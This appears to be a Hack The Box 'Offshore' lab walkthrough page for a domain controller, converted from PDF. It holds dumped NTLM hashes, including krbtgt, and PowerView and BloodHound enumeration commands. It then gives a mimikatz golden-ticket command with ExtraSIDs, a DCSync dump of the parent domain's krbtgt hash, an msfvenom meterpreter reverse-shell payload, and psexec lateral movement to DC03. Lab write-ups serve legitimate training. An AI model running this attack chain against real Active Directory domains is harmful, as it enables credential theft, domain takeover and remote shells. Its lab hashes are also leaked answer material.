# 2. 172.16.2.6 (DC02)   DEV.ADMIN

> Imported from `/tmp/opencode/htb_archives/pro/Offshore/Offshore/2. DEV.ADMIN/2. 172.16.2.6 (DC02) - DEV.ADMIN.pdf`
> Category: `misc`

## Page 1

172.16.2.6 (DC02) - DEV.ADMIN

172.16.2.6 (DC02) - DEV.ADMIN

Domain Users Hashes

Administrator:500:aad3b435b51404eeaad3b435b51404ee:c61f43b6a4db26767147138
36b7d2ea6:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c
0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:9404def404bc198fd9830a3483869e
78:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59
d7e0c089c0:::
IIS_dev:1105:aad3b435b51404eeaad3b435b51404ee:ce18f9730484ed029749730e2f82
b147:::
joe:1604:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
:::
DC02$:1000:aad3b435b51404eeaad3b435b51404ee:9498dea1eeddb87029e8e95756d4d8
fa:::
WS03$:1104:aad3b435b51404eeaad3b435b51404ee:af5e2e3b14b92982e9171727b44631
50:::
akp$:9601:aad3b435b51404eeaad3b435b51404ee:4e35b802576f770e77851bab9d4ae16
8:::
ADMIN$:1103:aad3b435b51404eeaad3b435b51404ee:34ed2d350a1264af3be2bd93e16a8
477:::
CORP$:1109:aad3b435b51404eeaad3b435b51404ee:f0e1e025bf1f7ad09ffcbc4169cddd
f4:::


PowerView enumeration
  Map for domain trusts available

Get-DomainTrust

## Page 2

BloodHound and PowerView
Upload SharpHound.ps1 onto the DC02 and collect the loot.zip


 Invoke-BloodHound -CollectionMethod all -ZipFileName loot.zip


   Domain trust




Ping admin.offshore.com in order to get the subnet. Lets run pingsweep to scan the available
computers on the network with meterpreter module (multi/gather/ping_sweep)

## Page 3

We have targets in ADMIN.OFFSHORE.COM

Checked available users on ADMIN.offshore.com

 Get-DomainUser -Domain admin.offshore.com | select samaccountname




Checked availbale computers on ADMIN.offshore.com


 Get-DomainComputer -Domain admin.offshore.com | select dnshostname

## Page 4

Golden Ticket Attack with ExtraSIDS

Reference: http://www.harmj0y.net/blog/redteaming/mimikatz-and-dcsync-and-extrasids-oh-my/

Get the administrator account sid and also krbtgt sids for Primary Domain (ADMIN.offshore.com)

 wmic useraccount get name,sid




Golden ticket generated with this command

 kerberos::golden /domain:dev.admin.offshore.com /user:Administrator
 /sid:S-1-5-21-1416445593-394318334-2645530166
 /krbtgt:9404def404bc198fd9830a3483869e78 /sids:S-1-5-21-1216317506-
 3509444512-4230741538-519 /ptt

## Page 5

lsadump::dcsync /user:admin\krbtgt /domain:admin.offshore.com




Credentials:
 Hash NTLM: ea9112d4beb759907688c9e267eff246
   ntlm- 0: ea9112d4beb759907688c9e267eff246
   lm   - 0: 07d8b0f36d728f21d121a38182ca0055

## Page 6

run klist to see the list of kerberos ticket generated




We can now access the C$ direcotry, veryfy with this command

 dir \\dc03.admin.offshore.com\c$


 net use O: \\dc03.admin.offshore.com\c$


Lets use psexec.exe method

** steps **

    create a msfvenom payload


 msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=1335 -f
 exe -o route.exe


    upload it on the DC02, and copy from DC02 to DC03 through c$ shares


 copy route.exe \\dc03.admin.offshore.com\users\public\documents\route.exe


    use psexec.exe to execute the stager

 psexec.exe -accepteula \\dc03.admin.offshore.com\ cmd /c
 C:\users\public\documents\route.exe

## Page 7

We now have a session on DC03
